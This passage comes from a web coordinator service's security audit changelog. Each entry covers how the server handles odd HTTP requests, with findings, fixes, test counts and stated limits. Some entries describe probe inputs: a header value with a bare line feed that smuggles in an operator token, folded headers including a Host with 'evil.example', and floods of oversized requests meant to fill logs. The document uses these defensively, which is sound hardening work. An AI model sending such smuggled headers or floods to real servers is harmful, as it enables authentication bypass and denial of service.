`python -m app.serve` runs it, uvicorn's plain h11 reader and its httptools reader), one
address, no token. Each request had `Expect: 100-continue`; after the final reply the client
left the body out and sent two `GET /health`:

    refused before the body was read              reply     Connection: close   GETs answered
    ambiguous query (plain-query-v1)              400       no                  1 of 2
    request from a web page (browser-guard-v1)    403       no                  1 of 2
    too many requests (rate limit)                429       no                  1 of 2

The missing answer is the first GET: the coordinator had read it as the refused request's body
and thrown it away. Behind a proxy that shares its connections between visitors, the next
visitor's request is the one that disappears or is cut in two. Requests whose body *was* asked
for (any route that reads its body; a 404 or 405, because a guard reads every POST body to
check its size) got `100 Continue` first, so client and server agreed.

Fixed (new `app/expect_close.py`, standard library only): `ExpectClose` sits outside the whole
app, just inside `no-store-v1`, and watches each request that carries an `Expect` header. If the
reply starts before anything asked for the body (so no `100 Continue` went out), the reply says
`Connection: close` (replacing any other Connection header) and uvicorn closes the connection
after it, with either reader. A request without `Expect`, or one whose body was asked for, is
untouched: its client sends the body whatever the reply, and the server already throws a
refused body away correctly (`no-get-body-v1`). The worker and operator tools (httpx) never
send `Expect`.

Same probe after: all three refusals say `Connection: close` and the connection closes, so
nothing is read as a body and nothing is answered out of turn; real curl with a 4 KB body and
`Expect: 100-continue` still gets its job accepted, and a refused one gets its 400 at once.

Tests: 38 in `tests/test_expect_close.py` (real servers with all three readers, real curl
where installed); **11 fail on 0.5.268** with the new file present but not wired in. The 27 that
pass on both test the file on its own and honest use. 8 deliberate breaks of the fix: **7
caught**; the 8th (dropping the "only HTTP requests" check) changes nothing observable, because
the other ASGI messages carry no headers.

Honest limits: the coordinator still said `100 Continue` to a stranger before checking a token
on a route that reads its body (the body was read, up to `MAX_BODY_BYTES`, then refused 401 or
403); the hundred-and-sixty-fifth pass (0.5.272, `expect-auth-v1`, below) stops that for a
request with no credential at all. A proxy in front that answers `100 Continue` itself and then drops the body is
outside what the coordinator can see.

## A request body sent as it is, never coded (0.5.270, `plain-coding-v1`)

Code audit, hundred-and-sixty-third pass. `plain-type-v1` (0.5.260) made every body say it is
plain JSON in one spelling. This pass asks the same of the other header that tells a reader
*how* to read the body: `Content-Encoding`, which says the bytes are compressed (`gzip`, `br`,
`deflate`, ...) and have to be unpacked before they mean anything.

Shown on 0.5.269 (FastAPI 0.163.1; `POST /v1/jobs` with a valid submitter token,
`Content-Type: application/json` and the same plain JSON body each time):

    Content-Encoding                      result on 0.5.269
    gzip                                  200, job queued
    br                                    200, job queued
    deflate                               200, job queued
    x-evil (a coding nobody knows)        200, job queued
    gzip, identity                        200, job queued
    (empty value)                         200, job queued
    identity                              200, job queued
    gzip, body really gzip-compressed     400 "There was an error parsing the body"

The coordinator never looks at `Content-Encoding`; it read the raw bytes as JSON whatever the
header said. A filter or proxy in front that honours the header tries to unzip a body labelled
`gzip`, fails, and may pass it on unchecked; one that does unzip a really compressed body sees
valid JSON the coordinator then can't read. Two readers, two different bodies: the same family
as `plain-type-v1`. RFC 9110 8.4.1 also says a sender shouldn't put `identity` in this header.

Fixed (`plain-coding-v1`, new `app/plain_coding.py`, standard library only). Right after
`plain-type-v1`, before the browser guard, the rate limiter, any route or token check, a request
that carries a `Content-Encoding` header at all (any value, with or without a body, two of them
too) gets `415 unsupported media type: ...` with `Connection: close` and `Accept-Encoding:
identity` (RFC 9110 15.5.16: a 415 caused by a coding ought to say which codings would be
accepted; `identity` means none). The body is never read. `/health` is not exempt; a refusal
uses no rate-limit bucket and never counts as a failed login; the line is still logged.
`Accept-Encoding` on a request (asking for a compressed *reply*) is a different header and is
left alone.

Honest use is unchanged: httpx and requests (the worker, the operator tools, `submit`,
`challenge_pool`, the rehearsal), the test client and the docs' curl lines never send
`Content-Encoding` on a request; two tests now check that no client of ours sets it and no
documented curl line sends it.

Tests: 68 in `tests/test_plain_coding.py` (no header is fine; 18 values refused; with or without
a body; header names in any case; two headers; other headers left alone; a short plain reason;
through the app: each finding queues nothing, a really compressed body gets a clear 415, the
connection is closed, `Accept-Encoding: identity` and `Cache-Control: no-store` are on the
refusal, honest JSON and `json=` still work, asking for a compressed reply is still fine, a GET
with the header is refused, the operator pause is guarded, refused before the rate limiter, the
token check and the browser guard, `plain-type-v1`'s reason comes first for a mistyped body,
logged; our clients and docs; a real uvicorn server with both parsers: the seven findings,
nothing read after a refusal on a kept-open connection, honest JSON still taken), plus one line in
`tests/test_no_store.py`. **29 fail on 0.5.269** with the new file present but not wired in.
Ten deliberate breaks (connection kept open, 400 instead of 415, no `Accept-Encoding`, `identity`
allowed, only bodies checked, the header name's case, an empty value allowed, only known codings
refused, the check moved after the browser guard, no reason given): **10 of 10 caught**.

Honest limits: a proxy in front that unzips a body itself and strips the header before passing
it on is outside what the coordinator can see (it then gets plain JSON, which is fine). Other
body-describing request headers (`Content-Range`, `Content-MD5`, `Digest`) were still ignored;
the next pass (0.5.271, `whole-body-v1`, below) refuses them.

## A request body sent whole, with no checksum we would ignore (0.5.271, `whole-body-v1`)

Code audit, hundred-and-sixty-fourth pass. `plain-coding-v1` named the request headers that
describe a body and that the coordinator still ignored. This pass asks the same question of them.

Shown on 0.5.270 (FastAPI 0.163.1; `POST /v1/jobs` with a valid submitter token,
`Content-Type: application/json` and the same plain JSON body each time):

    extra header                                      result on 0.5.270
    Content-Range: bytes 0-43/100                     200, job queued
    Content-Range: bytes 10-53/*                      200, job queued
    Content-MD5: <checksum of a different body>       200, job queued
    Digest: SHA-256=<checksum of a different body>    200, job queued
    Content-Digest: sha-256=:<different body>:        200, job queued
    Repr-Digest: sha-256=:<different body>:           200, job queued
    Content-Digest: x (not a checksum at all)         200, job queued

`Content-Range` on a request says "this body is only bytes 0-43 of a 100-byte whole". The
coordinator took the part as the whole request; RFC 9110 14.5 says a server sent a partial body
it doesn't support must answer 400. The checksum headers say "check the body against this
fingerprint"; the coordinator never checked, so a body changed on the way was taken as if it
matched. A reader in front that joins parts or checks sums would see a different request, or
refuse one the coordinator took: two readers, two answers, the same family as the last passes.

Fixed (`whole-body-v1`, new `app/whole_body.py`, standard library only). Right after
`plain-coding-v1`, before the browser guard, the rate limiter, any route or token check, a
request that carries `Content-Range`, `Content-MD5`, `Digest`, `Content-Digest` or `Repr-Digest`
(any value, even a correct checksum, with or without a body, any case) gets
`400 ambiguous request: ...` with `Connection: close`. The body is never read, no rate-limit
bucket is used, it never counts as a failed login, and the line is logged. Left alone on
purpose: `Want-Content-Digest` and `Want-Repr-Digest` (they ask for a checksum on the *reply*,
which a server may ignore) and `Range` (asks for part of a reply; the coordinator always sends
all of it). `python -m app.whole_body` prints the refused headers, with no server.

Honest use is unchanged: httpx and requests (the worker, the operator tools, `submit`,
`challenge_pool`, the rehearsal), the test client and the docs' curl lines never send these
headers; two tests keep it that way.

Tests: 79 in `tests/test_whole_body.py` (no such header is fine; the seven findings and eight
other values refused with the right reason; with or without a body; names in any case; the
refused list; `Want-*`, `Range` and look-alike names left alone; short plain reasons; through the
app: each finding queues nothing, honest JSON and `json=` still work, asking about the reply is
still fine, a GET is refused too, the operator pause is guarded, refused before the rate limiter,
the token check and the browser guard, `plain-coding-v1`'s 415 comes first for a coded body,
logged; our clients and docs; a real uvicorn server with both parsers: the seven findings,
nothing read after a refusal on a kept-open connection, honest JSON still taken; the reference
command), plus one line in `tests/test_no_store.py`. **29 fail on 0.5.270** with the new file present but not wired in.
Eleven deliberate breaks (connection kept open, 415 instead of 400, only `Content-Range`, only the
checksums, the name's case, an empty value allowed, only bodies checked, `Want-Content-Digest`
refused too, no reason given, the wrong reason for `Digest`, not wired in): **11 of 11 caught**.

Honest limits: the coordinator still doesn't *verify* checksums; it refuses them, because a
check it doesn't do is worse than none a sender can rely on. A proxy in front that strips these
headers before passing the request on is outside what the coordinator can see.

## No `100 Continue` for a request that has no credential at all (0.5.272, `expect-auth-v1`)

Code audit, hundred-and-sixty-fifth pass. `expect-close-v1` (0.5.269) wrote down that the
coordinator still said `100 Continue` to a stranger before looking for a token. `Expect:
100-continue` (RFC 9110 10.1.1) is there so a server can read the head and refuse *before* the
client sends the body; saying "go ahead" to a request that is certain to be refused wastes it.

Shown on 0.5.271 with raw sockets against the real coordinator (`GuardedH11Protocol`, as
`python -m app.serve` runs it, and uvicorn's httptools reader), one address, a 4 KB job body
held back behind `Expect: 100-continue`:

    POST route                     credential sent           answer on 0.5.271
    /v1/jobs                       none                      100 Continue, then 403
    /v1/operator/pause             none                      100 Continue, then 403
    /v1/enrollments                none                      100 Continue, then 403
    /v1/challenges                 none                      100 Continue, then 403
    /v1/workers/{id}/revoke        none                      100 Continue, then 403
    /v1/jobs/next                  none                      100 Continue, then 401
    /v1/jobs/{id}/submit           none                      100 Continue, then 401
    /v1/jobs/next                  Authorization: Basic ...  100 Continue, then 401

Each time the client sent the whole body (up to `MAX_BODY_BYTES`, 64 KiB by default), and the
coordinator read it, checked its size, parsed and validated it, and only then said "token
required" or "worker key required".

Fixed (`expect-auth-v1`, new `app/expect_auth.py`, standard library only). In the request
middleware, after the browser guard and the rate limiter and before the route runs: for a POST
carrying any `Expect` header to one of those seven routes, if the head has no usable credential
(operator routes: a non-empty `X-Operator-Token`; `POST /v1/jobs`: a non-empty operator or
submitter token; worker routes: `Authorization: Bearer <key>`, scheme in any case), the reply is
the route's own missing-credential answer, produced by calling the route's own check
(`require_operator`, `require_job_creator`, `authenticate_worker`) with nothing, so the words,
status and `WWW-Authenticate` can't drift from what the route says. Nothing asked for the body,
so no `100 Continue` goes out and `expect-close-v1` closes the connection. As before, a missing
credential is not a failed login, and an empty token gives its guess slot back.
`python -m app.expect_auth` prints the routes and the header each needs, with no server.

Left alone on purpose: a request that carries a credential, right or wrong, still gets
`100 Continue` and is checked after the body, so a wrong token is counted toward the lock-out
in the one place that counts them; `POST /v1/workers/register` (its enrollment code is in the
body); every request without `Expect` (its client sends the body anyway). A test fails if a new
POST route is added without saying which kind it is.

Honest use is unchanged: the worker and the operator tools never send `Expect` (a test keeps it
that way), and curl with a long body and a token still gets `100 Continue`. Without a token,
real curl now gets its 403 with 0 bytes uploaded.

Tests: 100 in `tests/test_expect_auth.py` (each route and its credential; other paths, other
methods and requests without `Expect` left alone; any `Expect` value; tokens right or wrong let
the body come, empty ones don't; Bearer in any case, Basic and blank keys don't count; the first
header value is the one read; every POST route listed one way or the other; the reference
command; through the app: the route's own words before the body for all seven, the same words
after the body without `Expect`, the "disabled" messages, not a failed login, guess slots given
back, a wrong token still read and counted, honest clients and registration unchanged, our
clients never send `Expect`; real servers with all three uvicorn readers: no `100 Continue`,
connection closed, nothing answered after; a wrong token still gets `100 Continue`; real curl).
**33 fail on 0.5.271** with the new file present but not wired in. Twelve deliberate breaks (not
wired in, only the lower-case `100-continue` value, any `Authorization` counted, the Bearer
scheme's case, registration checked too, an empty token counted, the early reply's own words,
no `WWW-Authenticate`, applied without `Expect`, any method, the submitter token forgotten, the
last header value read): **12 of 12 caught**.

Honest limits: a request with a *wrong* credential still sends its body before being refused
(checking it early would add a second place that counts failed logins). A proxy in front that
answers `100 Continue` itself is outside what the coordinator can see.

## Every page you can GET you can also HEAD (0.5.273, `head-v1`)

Code audit, hundred-and-sixty-sixth pass. The last passes asked how the coordinator reads odd
requests; this one asks about the most ordinary request after `GET`: `HEAD`, "send me the
head of this page, not the body". RFC 9110 9.1 says a general-purpose server MUST support
`GET` and `HEAD`. It's what `curl -I`, link checkers and many uptime monitors send.

Shown on 0.5.272 with raw sockets and real curl against the real coordinator, with all three
of uvicorn's readers (`GuardedH11Protocol`, as `python -m app.serve` runs it, plain h11 and
httptools): all ten GET routes, `/health` included, answered `HEAD` with **405 Method Not
Allowed** and `Allow: GET`. `curl -I http://127.0.0.1:8000/health` said 405, so a monitor
that checks with HEAD would call a healthy coordinator broken. FastAPI's routes, unlike plain
Starlette ones, don't add HEAD by themselves.

Fixed (`head-v1`, new `app/head_too.py`, standard library only): just before the app is
wrapped and its routes checked, every route that answers GET answers HEAD too. A HEAD runs
the very same code as the GET (every guard, the rate limit, the token check and the
failed-login count), gets the same status and headers (`Content-Length` included), and
uvicorn sends no body after it, under all three readers. POST routes never answer HEAD:
`HEAD /v1/jobs` is 405 naming only POST, and `HEAD /v1/jobs/next` is the read-only job page
for an id "next" (404), exactly what GET gets, so a HEAD can never claim a job.
`app/no_framework_pages.py` lists the HEAD routes beside the GET ones, so HEAD on any other
route stops the app from starting. Now:

    curl -I http://127.0.0.1:8000/health                    # HTTP/1.1 200 OK, no body
    curl -I http://127.0.0.1:8000/v1/operator/health        # 403 without the token, as GET

Tests: 54 in `tests/test_head_too.py` (the rule on its own; HEAD exactly where GET is served
and an app with HEAD on a POST route refused; each GET route with and without the operator
token: same status, type, length and safety headers as GET, no body; POST routes never answer
HEAD and nothing in the ledger changes; a GET route's 405 names HEAD too; the token, the
failed-login lock-out, the rate limit, the browser guard and the no-body rule apply to HEAD
as to GET; on real servers with all three readers, a HEAD then a GET on one connection get
two whole replies with nothing in between, and real `curl -I`), plus one count in
`tests/test_no_framework_pages.py`.

Honest limits: `OPTIONS` still gets 405 (the RFC doesn't require it, and no client of ours
sends it). A proxy in front that turns HEAD into GET, or answers HEAD itself, is outside what
the coordinator can see.

## No software name in replies (0.5.274, `no-banner-v1`)

Code audit, hundred-and-sixty-seventh pass. The last passes asked what the coordinator
*reads*; this one asks what every reply *says about the coordinator itself* that nobody asked
for. Shown on 0.5.273 with the real `python -m app.serve` and `curl -I`, no token: every reply
(`/health`, a 404, a 403 "token required", a 422, a guard's 400, and uvicorn's own 400 for a
line it can't read when the httptools reader is used) carried

    server: uvicorn

uvicorn adds that line by default, *after* the app has built the reply, so the reply wrapper
(`no-store-v1`) could never see it. It tells any stranger which web server software runs the
coordinator, which is the first thing an automated scanner looks for when it picks attacks.
Nothing of ours reads it, and RFC 9110 10.2.4 makes it optional.

Fixed (`no-banner-v1`, new `app/no_banner.py`, standard library only): `python -m app.serve`
starts uvicorn with `server_header=False`. No reply names the software any more; `Date` stays
(RFC 9110 6.6.1 asks a server with a clock to send it) and nothing else about a reply changes:

    curl -I http://127.0.0.1:8000/health      # no "server:" line

Tests: 32 in `tests/test_no_banner.py` (the option on its own; `python -m app.serve` passes it
to uvicorn; the finding kept as a record, uvicorn's default naming itself under both readers;
with the option, seven kinds of reply under both readers carry no `Server` line and still a
`Date`; the real `python -m app.serve` end to end, where the app's own `Cache-Control:
no-store` is still on every reply it makes). 2 fail on 0.5.273; turning the option back on
fails 16.

Honest limits: started with uvicorn's own command instead, replies still say `server:
uvicorn` unless you add `--no-server-header` (that command already warns it lacks
`python -m app.serve`'s limits). Hiding the name is a small extra, not a defence on its own:
how a server answers can still give it away, so keeping the locked packages up to date (the
weekly vulnerability check) is what really counts. A proxy in front may add its own `Server`
line; that's outside what the coordinator can see.

## A request line the coordinator knows, short enough to log (0.5.275, `request-line-v1`)

Code audit, hundred-and-sixty-eighth pass. The last passes asked what the coordinator reads
and what each reply says about it; this one asks what a stranger's request can make the
coordinator *write*. Every request, refused or not, gets one line in the access log
(`bnh.access`) with its method and path. Shown on 0.5.274 with the real `python -m app.serve`
and raw sockets, no token:

* a request whose method was 14,000 `X`s got 405 and a **14,212-byte** log line (uvicorn's
  h11 reader takes any "token" characters as a method, up to its 16 KB head limit);
* `GET /aaaa...` with 14,000 letters (all characters a path may hold) got 404 and a
  14,209-byte line. The longest path the coordinator serves is under 100 bytes;
* `get /health` (methods are case-sensitive, RFC 9110 9.1) and made-up methods like `FOO`
  got 405 with `Allow: GET, HEAD`, as if the coordinator knew them.

An honest log line is about 215 bytes, so each such request wrote what 65 honest ones do,
and all of it before the rate limiter, which never counts these early refusals: a few
thousand a minute fill the disk the ledger lives on.

Fixed (`request-line-v1`, new `app/request_line.py`, standard library only), checked right
after `plain-head-v1`, before the browser guard, the rate limiter, any route or token check,
with the connection closed:

* a method that isn't one of the nine standard ones written in capitals (GET, HEAD, POST,
  PUT, DELETE, CONNECT, OPTIONS, TRACE, PATCH) gets **501 Not Implemented** (RFC 9110
  15.6.2). PUT, DELETE, OPTIONS, TRACE, PATCH and CONNECT still get 405 with `Allow`;
* a path over 256 bytes or a query string over 2,048 bytes gets **414 URI Too Long**. The
  worker's longest request (an 80-character id and 16 model hashes in `pins`) is about
  1,200 bytes of query;
* the access log shows at most 60 characters of a method it doesn't know or a path over 256
  bytes, cut with "..." and the full length. This holds for every log line, the other
  guards' refusals included.

    python -m app.request_line      # prints the known methods and the limits

Tests: 55 in `tests/test_request_line.py` (the rule on its own; the worker's real next-job
request fits well inside; through the app; raw sockets on `python -m app.serve`'s guarded h11,
plain h11 and httptools; the real command end to end, where no log line is longer than 600
bytes). 22 fail on 0.5.274; 10 deliberate breaks of the fix, 10 caught.

Honest limits: under uvicorn's httptools reader, methods httptools doesn't know (`get`,
`FOO`) get httptools' own 400 before the coordinator sees them (the tests record this); the
Quick start uses h11. A proxy in front keeps its own logs and limits. The rate limiter still
doesn't count early refusals, so the log still grows by one short line per refused request;
keep the log on a disk with room, or rotate it.

## A request head no bigger than any client of ours sends (0.5.276, `head-size-v1`)

Code audit, hundred-and-sixty-ninth pass. 0.5.275 limited the request *line*; this one looks
at the header lines after it. Shown on 0.5.275 with the real `python -m app.serve` and raw
sockets, no token:

* whether a big head was taken depended on how the network cut it up, not on what it said:
  the same `GET /health` with 2,000 header lines (21 KB) got **200** sent in one piece and
  **400** sent in 4 KB pieces, and one 100,000-byte header line got 200 in one piece.
  uvicorn's h11 reader only refuses a head that is still *unfinished* past 16 KB, so
  whatever arrives in one read goes through whole;
* so thousands of header lines reached the app, where every guard before the rate limiter
  reads the header list (a request with 5,000 of them took about three times as long);
* the refusal, when it came, was uvicorn's plain-text `400 Invalid HTTP request received.`
  with no `Date`, though h11 itself marks the case 431 (RFC 6585 5).

Fixed (`head-size-v1`, new `app/head_size.py`, standard library only):

* checked first of all in the app, before every other guard, the rate limiter and any
  token check, under every reader, with the connection closed: more than 100 header lines,
  or a head over 8,192 bytes, gets **431 Request Header Fields Too Large**. Those are
  Apache's defaults; the worker sends 7 lines, and its biggest head (an 80-character id,
  16 pinned models and its key) is about 1,430 bytes;
* `python -m app.serve`'s connection answers a head h11 refuses as unfinished past 16 KB
  with 431 too, instead of uvicorn's 400; operator health counts these under
  `slow_clients.cut.head_too_large`.

So every head over 8 KB gets the same 431 however it arrives.

    python -m app.head_size      # prints the limits

Tests: 49 in `tests/test_head_size.py` (the rule on its own; the worker's real request fits
well inside; through the app; raw sockets on guarded h11, plain h11 and httptools, in one
piece and in 4 KB pieces; the real command end to end). 23 fail on 0.5.275 with the new file
present but not wired in; 8 deliberate breaks of the fix, 8 caught.

Honest limits: started with plain `uvicorn` instead of `python -m app.serve`, a head still
unfinished past 16 KB gets uvicorn's own 400 (the app's 431 still covers 8-16 KB). h11 has
already read the whole head before the app can refuse it, so the limit saves the guards'
work, not h11's; that work is bounded by h11's 16 KB limit or one network read. A proxy in
front has its own head limits, usually 8 KB a line.

0.5.280 (`h11-delivery-v1`, a test fix, no change to the coordinator): CI on 0.5.279 failed
once because the raw-socket test expected plain `uvicorn` h11 to answer 431 for the
100,000-byte line sent in one write; the network handed it over in two reads, so h11 refused
it as unfinished with its own 400, exactly the limit above. The push run of the same commit
passed. For plain h11 and a head over 16 KB the test now accepts 431 or uvicorn's 400 (and
checks which one it got); `python -m app.serve`'s connection, httptools and every smaller
head still have exactly one right answer. A new test sends the same line in two 50 KB writes
on purpose and sees the 400 every time.

## Request lines that end one way only (0.5.277, `plain-lines-v1`)

Code audit, hundred-and-seventieth pass. 0.5.259 (`plain-head-v1`) left two shapes "for a
later pass" because the app only ever sees h11's tidied result: bare line feeds (`\n` without
`\r`) and folded header lines (a line starting with a space or tab, which h11 joins to the
line before). `python -m app.serve`'s own connection sits right in front of h11, so it can
read the raw bytes. Shown on 0.5.276 with the real `python -m app.serve`, raw sockets:

* `GET /health` with every line ended by a bare `\n`, or a head ended by `\n\n` or `\n\r\n`:
  **200**; a job queued (`POST /v1/jobs`) with every line ended by `\n`: **200**;
* `X-Note: hi\nX-Operator-Token: <token>`, sent as one CRLF line: h11 split it at the `\n`
  and **opened operator health**. A proxy in front that splits lines only at CRLF sees one
  `X-Note` header and no token, so a rule there like "strip X-Operator-Token from outside
  requests" never fires;
* `X-Note: hi`, then ` X-Operator-Token: wrong` folded under it, then the right token: h11
  folded the wrong one into `X-Note` and opened operator health, while a reader that doesn't
  fold (RFC 9112 5.2 deprecates folding) sees two tokens;
* `Host: 127.0.0.1` with ` evil.example` folded under it: h11 made the Host
  `127.0.0.1 evil.example` and answered 200.

Fixed (`plain-lines-v1`, new `app/plain_lines.py`, standard library only): as h11 takes each
head (and chunked trailers) from its buffer, `python -m app.serve`'s connection checks the raw
bytes: every `\r` followed by `\n`, every `\n` after a `\r`, no line starting with a space or
tab. A head that breaks the rule gets **400** with a short text body naming which part (never
what was sent), the connection closed, counted in operator health as
`slow_clients.cut.lines_not_plain`. A whole head over 16 KB arriving in one piece gets 431
there (it can't be checked cheaply, and `head-size-v1` refuses any head over 8 KB anyway). The
body is not part of the head: a JSON body with raw line feeds is still taken.

Already refused by h11 and now standing tests: a `\r` inside a line (now refused by this rule
first), two spaces in the request line, a space before a header's colon, an empty line before
the request line.

    python -m app.plain_lines      # prints the rule

Tests: `tests/test_plain_lines.py` (the rule on its own; a test that fails if a newer h11
renames the buffer the guard watches; raw sockets against guarded h11 with eleven refused
shapes, five honest ones and h11's own refusals; a CRLF cut between two reads still passes;
one byte at a time; kept-alive requests; plain h11 still taking them, kept as a record; the
real command end to end).

Honest limits: started with plain `uvicorn app.main:app ...` instead of `python -m app.serve`,
none of this is in place, and uvicorn's httptools reader also takes bare line feeds (that
command already warns it lacks `python -m app.serve`'s limits). The guard wraps a private
part of h11 (its receive buffer); the hash-pinned h11 0.16.0 is the one tested, and a test
fails if a newer one changes it. A proxy in front has its own rules.

## A log a stranger can't fill without end (0.5.278, `log-budget-v1`)

Code audit, hundred-and-seventy-first pass. 0.5.275 made each log line short; this pass
counts how many lines a stranger can make. Every request leaves an access line, and every
early refusal a second line with the reason. The log goes to standard error, which you usually
send to a file on the same disk as the ledger. Shown on 0.5.277 with the real
`python -m app.serve`, raw sockets from one address, no token, 8 kept-alive connections for
10 s:

    requests sent                     replies   log written in 10 s
    GET /health (never rate-limited)    5,200     1.1 MB
    GET /v1/ledger/public              22,200     9.0 MB (most were 429, two lines each)
    GET /nope                          19,000     7.5 MB (most were 429, two lines each)

The rate limiter refused the flood, but each refusal still wrote about 400 bytes, and
`/health` is never limited. About 0.9 MB a second from one machine on a two-core test box:
some 3 GB an hour. A full disk then stops the ledger taking results too.

Fixed (`log-budget-v1`, new `app/log_budget.py`, standard library only): each request's lines
come out of two budgets that refill at a steady rate, one per client
(`LOG_LINES_PER_CLIENT_PER_MINUTE`, default 480, twice the default rate limit; 0 = off) and one
for all clients together (`LOG_LINES_PER_MINUTE`, default 6,000, at least the per-client
number). A client is grouped the way the rate limiter groups it (one IPv6 /64 is one client).
A client already over its own budget uses none of the shared one, so one noisy machine can't
push everyone else's lines out. A request with no budget left is answered exactly as before
(same status, headers and rate limiting); only its lines are left out. At most once a minute a
`log lines skipped` warning says how many requests weren't logged and from how many clients;
operator health shows the totals under `log_budget` and warns. A 5xx reply or an exception is
always logged.

Same probe after: the three floods wrote 122 KB, 33 KB and 32 KB (from 17.7 MB in all), every
request still got its reply, and one `log lines skipped` warning counted the 61,574 requests
left out.

Tests: 22 in `tests/test_log_budget.py` (the budgets on their own: refill, one noisy client
vs. the rest, many clients vs. the shared budget, off, one summary a minute, a bounded client
table, the settings; through the app: honest traffic all logged, a `/health` flood, a
rate-limited flood keeping its 429s and `Retry-After`, early refusals keeping their 501 and
414, a 503 and an exception always logged; a real server with two source addresses; the real
command end to end). 9 fail on 0.5.277; 7 of 7 deliberate breaks caught.

Honest limits: lines the routes write themselves (`job created`, `worker enrolled`, a wrong
token) need a credential or are capped by the lock-out, so they aren't counted. With many
addresses at once, honest clients' lines can be left out too once the shared budget is empty
(the warning says so; their requests are unaffected). The summary line is written with the next
request after a minute, not on a timer. This limits how fast the log grows, not how big it
gets over months: rotate or cap the log file all the same (`logrotate`, or journald's
`SystemMaxUse`). A proxy in front keeps its own logs.

## One expectation the coordinator knows, sent one plain way (0.5.279, `plain-expect-v1`)

Code audit, hundred-and-seventy-second pass. `Expect: 100-continue` (RFC 9110 10.1.1) lets a
client send a request's head, wait for the server to say `100 Continue`, and only then send
the body. `expect-close-v1` (0.5.269) and `expect-auth-v1` (0.5.272) looked at what the
coordinator does with it; both took for granted that the header says `100-continue`. Shown on
0.5.278 with raw sockets against the real coordinator (`python -m app.serve`, and uvicorn's
httptools reader), `POST /v1/jobs` with a valid submitter token and the body held back:

    Expect header(s)                 python -m app.serve     httptools
    foo, empty, 100-continue;x=1     no 100, job queued      no 100, job queued
    100-continue, foo                100 Continue, queued    no 100, job queued
    foo, 100-continue                100 Continue, queued    no 100, job queued
    two headers: foo, 100-continue   100 Continue, queued    100 Continue, queued

An expectation nobody knows was ignored, where Apache httpd in front answers 417
Expectation Failed: two readers, two answers. A list got `100 Continue` from one reader and
nothing from the other, so whether the client was told to send its body depended on which
reader was running. And a reader in front that keeps only the first of two `Expect` headers
saw only `foo`.

Fixed (`plain-expect-v1`, new `app/plain_expect.py`, standard library only): right after
`whole-body-v1`, before the browser guard, rate limiter, any route, token check or ledger
write, a request may carry no `Expect` header, or exactly one saying `100-continue` (letters
in any case, spaces or tabs around it ignored). Anything else (another value, an empty one, a
list, parameters, the header twice) gets **417 Expectation Failed** with `Connection: close`
and a short reason. No `100 Continue` goes out, the body is never read, and it never counts as
a failed login. `python -m app.plain_expect` prints the rule, with no server.

Same probe after: all six shapes get 417 before any body is sent, with both readers, and no
job is queued; plain `Expect: 100-continue` still gets `100 Continue` and the job.

Tests: 79 in `tests/test_plain_expect.py` (the rule on its own; through the app: each shape
refused and nothing queued, honest spellings still queue, GET, operator pause and worker
routes, before the rate limiter, the token check and the browser guard, logged; our clients
and documented curl lines; a real server with `python -m app.serve`'s connection and with
httptools: refused before the body is asked for, the connection closed so a next request is
never read, `100 Continue` for the plain one; the reference command on the standard library
alone; the real command end to end) and one line in `tests/test_no_store.py`. 36 fail on
0.5.278 with the new file present but not wired in. 9 of 10 deliberate breaks caught; the one
missed (the refusal without its own `Connection: close`) changes nothing a client sees,
because `expect-close-v1` already closes every early reply to a request that carries `Expect`.

Honest limits: `Expect: 100-continue` on a request with no body (a GET, or a POST with
`Content-Length: 0`) is still taken: RFC 9110 says a client must not send it there, but nothing
waits for a body that isn't coming. Under httptools, a plain `100-continue` with spaces after it
gets no `100 Continue` (httptools compares the raw value); the coordinator takes it and the
client sends its body after its own short wait (curl waits 1 s). A proxy in front has its own
rules.

## Tests

    cd prototype
    . .venv/bin/activate
    pytest -q

A GitHub Actions workflow runs these tests on pushes and pull requests affecting prototype files, site files or workflows.

**Tests may not leave the process changed (`test-leaks-v1`, 0.5.142).** `tests/conftest.py` takes a snapshot before every test of what one test could leave behind for all later tests in the same Python process: the umask, the working folder, environment variables, signal handlers, resource limits, the socket timeout, `logging.disable`, `sys.path`, and a dozen library functions tests swap for fakes (`time.time`, `os.replace`, `socket.socket` and so on). A test that leaves any of them changed fails at teardown with what changed (variable *names* only, never their values) and the change is put back so the next test starts clean. `monkeypatch` changes are undone first and never count. It found two: `tests/test_check_out.py` left umask 077 behind (it restored the `os.umask` *function*, not the value), which made `test_sqlites_own_backup_would_have_been_readable_by_everyone` fail whenever it ran later in the same process; and `tests/test_settings_names.py` left a misspelled `BNH_COORDINATOR_KY` set. Not covered: threads or child processes a test leaves running, and module-level variables inside `app/`.

**Tests close the ledgers they open (`test-open-files-v1`, 0.5.143).** A coordinator built with `create_app` is never freed in a long test run: FastAPI keeps a module-level cache (up to 4,096 entries) keyed by each route function, and our route functions hold the ledger, so the ledger's files (the database, its `-wal` and `-shm` side files, an idle connection, the run lock) stayed open. One test process reached 1,670 open files, past the 1,024 a stock Ubuntu shell allows (`ulimit -n`), which ends in "Too many open files". `tests/conftest.py` now records every `Ledger` opened during a test and calls `close()` on it after the test and its fixtures finish (the ledger keeps working afterwards, as `close()` documents). A real coordinator builds one app per process, so the worker and coordinator code is unchanged. `tests/test_open_files.py` runs 60 coordinators in a separate pytest under a 160-file limit; it fails with "Too many open files" without the closing step.

**Tests may not leave programs or threads running (`test-leftovers-v1`, 0.5.144).** After every test, `tests/conftest.py` looks for child processes and threads the test started that are still running. It gives them 2 seconds to finish on their own, then fails the test with their names: the program's file name and pid only (its arguments can hold a prompt or a token, and this goes into CI logs), or the thread's name and the function it runs. A leftover program is stopped (SIGTERM, then SIGKILL if it ignores that) so it can't hold files, a port or a card during later tests; a thread can't be stopped from outside in Python, so it is only named. Helpers meant to be shared by all tests don't count: AnyIO's idle worker threads (Starlette's TestClient reuses them; they exit after a few idle seconds) and multiprocessing's resource tracker or fork server. Child processes are read from Linux's `/proc/<pid>/task/*/children`; where that doesn't exist the check is skipped, never failed.

